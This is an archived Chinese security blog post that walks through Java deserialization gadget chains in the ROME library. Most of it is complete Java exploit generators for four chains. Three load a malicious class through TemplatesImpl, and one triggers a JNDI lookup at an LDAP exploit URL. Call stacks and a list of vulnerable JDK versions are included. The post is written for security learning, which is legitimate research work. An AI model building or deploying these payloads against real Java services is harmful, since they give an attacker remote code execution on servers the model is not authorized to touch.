---
title: Java-ROME反序列化链
author: ha2der
blog_name: Harder's Blog
blog_url: https://ha2der.github.io/
source_url: https://ha2der.github.io/0zouBo58XB
published_at: '2025-03-18'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 温故而知新
license: 版权归原作者所有
content_hash: sha256:7533a1909710319a8cead2abf51697cc22a0206668489ccf14d9a1469b552c11
---

> **原文标题**：Java-ROME反序列化链
> **作者 / 博客**：ha2der（[Harder's Blog](https://ha2der.github.io/)）
> **原文链接**：<https://ha2der.github.io/0zouBo58XB>
> **发布日期**：2025-03-18 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Java-ROME链

这条链子整体是通过ToStringBean#toString来触发_beanClass的getter实现rce的

![](./images/01.webp)

### ObjectBean利用链

exp:

```java
package org.example;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ObjectBean;
import javax.xml.transform.Templates;

public class Main {
    public static void main(String[] args) throws Exception {

        byte[] payloads = Files.readAllBytes(Paths.get("E:\\Download\\micro_service_seclab-main\\a\\target\\classes\\org\\example\\Calc.class"));

        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][] {payloads});
        setFieldValue(templates, "_name", "harder");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        ObjectBean delegate = new ObjectBean(Templates.class, templates);
        ObjectBean root = new ObjectBean(ObjectBean.class, new ObjectBean(String.class, "harder"));

        HashMap<Object, Object> map = new HashMap<>();
        map.put(root, "harder");
        map.put("1", "1");

        Field field = ObjectBean.class.getDeclaredField("_equalsBean");
        field.setAccessible(true);
        field.set(root, new EqualsBean(ObjectBean.class, delegate));

        serialize(map);
        unserialize("ser.bin");

    }

    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void  serialize(Object obj) throws IOException, IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

}
```

我们整条链子的调用栈是:

```shell
HashMap#readObject(java.io.ObjectInputStream)
HashMap#hash(Object)
ObjectBean#hashCode()
EqualsBean#beanHashCode()
ObjectBean#toString()
ToStringBean#toString()
ToStringBean#toString(String)
TemplatesImpl#getOutputProperties()
```

### BadAttributeValueExpException利用链

这个之前在cc中经常遇到的，cc中的调用是：

```shell
BadAttributeValueExpException#readObject()
TiedMapEntry#toString()
LazyMap#get()
ChainedTransformer#transform()
```

```java
package org.example;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ObjectBean;
import com.sun.syndication.feed.impl.ToStringBean;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;

public class Main {
    public static void main(String[] args) throws Exception {

        // 生成包含恶意类字节码的 TemplatesImpl 类
        byte[] payloads = Files.readAllBytes(Paths.get("E:\\Download\\micro_service_seclab-main\\a\\target\\classes\\org\\example\\Calc.class"));
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][] {payloads});
        setFieldValue(templates, "_name", "harder");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());
        ToStringBean toStringBean = new ToStringBean(templates.getClass(),templates);
        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(toStringBean);
        serialize(badAttributeValueExpException);
        unserialize("ser.bin");
        //new BadAttributeValueExpException();
    }

    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void  serialize(Object obj) throws IOException, IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

}
```

```shell
BadAttributeValueExpException#readObject()
ToStringBean#toString()
ToStringBean#toString(String)
TemplatesImpl#getOutputProperties()
```

### HotSwappableTargetSource利用链

这个是spring的原生链子来触发toSting来rce

```java
package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.org.apache.xpath.internal.objects.XString;
import com.sun.syndication.feed.impl.ToStringBean;
import org.springframework.aop.target.HotSwappableTargetSource;

import java.io.*;
import java.lang.reflect.Field;

import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {

        byte[] payloads = Files.readAllBytes(Paths.get("E:\\Download\\micro_service_seclab-main\\a\\target\\classes\\org\\example\\Calc.class"));
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][] {payloads});
        setFieldValue(templates, "_name", "harder");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        ToStringBean  toStringBean = new ToStringBean(TemplatesImpl.class,templates);

        XString xString = new XString("harder");
        HotSwappableTargetSource hotSwappableTargetSource = new HotSwappableTargetSource(toStringBean);
        HotSwappableTargetSource hotSwappableTargetSource1 = new HotSwappableTargetSource(xString);

        HashMap<Object,Object> hashMap = new HashMap();
        hashMap.put(hotSwappableTargetSource,hotSwappableTargetSource);
        hashMap.put(hotSwappableTargetSource1,hotSwappableTargetSource1);

        serialize(hashMap);
        unserialize("ser.bin");

    }

    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void  serialize(Object obj) throws IOException, IOException, IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

}
```

调用栈：

```shell
hashMap#readObject
hashMap#putVal
HotSwappableTargetSource#equals
Xstring#equals
ToStringBean#toString
```

### JdbcRowSetImpl利用链

```java
package org.example;

import com.sun.org.apache.xpath.internal.objects.XString;
import com.sun.rowset.JdbcRowSetImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ToStringBean;
import org.springframework.aop.target.HotSwappableTargetSource;

import javax.sql.rowset.JdbcRowSet;
import java.io.*;
import java.lang.reflect.Field;

import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {

        String url = "ldap://localhost:1222/Exploit";
        JdbcRowSetImpl jdbcRowSet = new JdbcRowSetImpl();
        jdbcRowSet.setDataSourceName(url);
        ToStringBean  toStringBean = new ToStringBean(JdbcRowSetImpl.class,jdbcRowSet);
        EqualsBean equalsBean = new EqualsBean(ToStringBean.class,toStringBean);
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put(equalsBean, "123");
        serialize(hashMap);
        unserialize("ser.bin");

    }

    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void  serialize(Object obj) throws IOException, IOException, IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

}
```

本质是通过getter触发jndi反序列化

所以这里还是会有jndi存在的问题

由于JDNI注入中`trustURLCodebase`的限制，这里限制的攻击版本为

- RMI：`JDK 6u132`、`JDK 7u122`、`JDK 8u113`之前
- LDAP：`JDK 7u201`、`8u191`、`6u211`、`JDK 11.0.1`之前

![](./images/02.webp)

![](./images/03.webp)

### toStringFuntionGetter

总结:

rome触发tostring然后任意beanclass类getter，从而导致rce，我把触发getter写到了函数toStringFuntion里面了

```java
package org.example;

import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ToStringBean;

import java.io.*;
import java.lang.reflect.Field;

import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {

    }

    public static void toStringFuntionGetter(Class beanClass, Object obj) throws IOException, ClassNotFoundException {
        ToStringBean  toStringBean = new ToStringBean(beanClass,obj);
        EqualsBean equalsBean = new EqualsBean(ToStringBean.class,toStringBean);
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put(equalsBean, "123");
        serialize(hashMap);
        unserialize("ser.bin");
    }
    public static void  serialize(Object obj) throws IOException, IOException, IOException {
        ObjectOutputStream oos =new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

}
```

### 参考:

https://goodapple.top/archives/1145
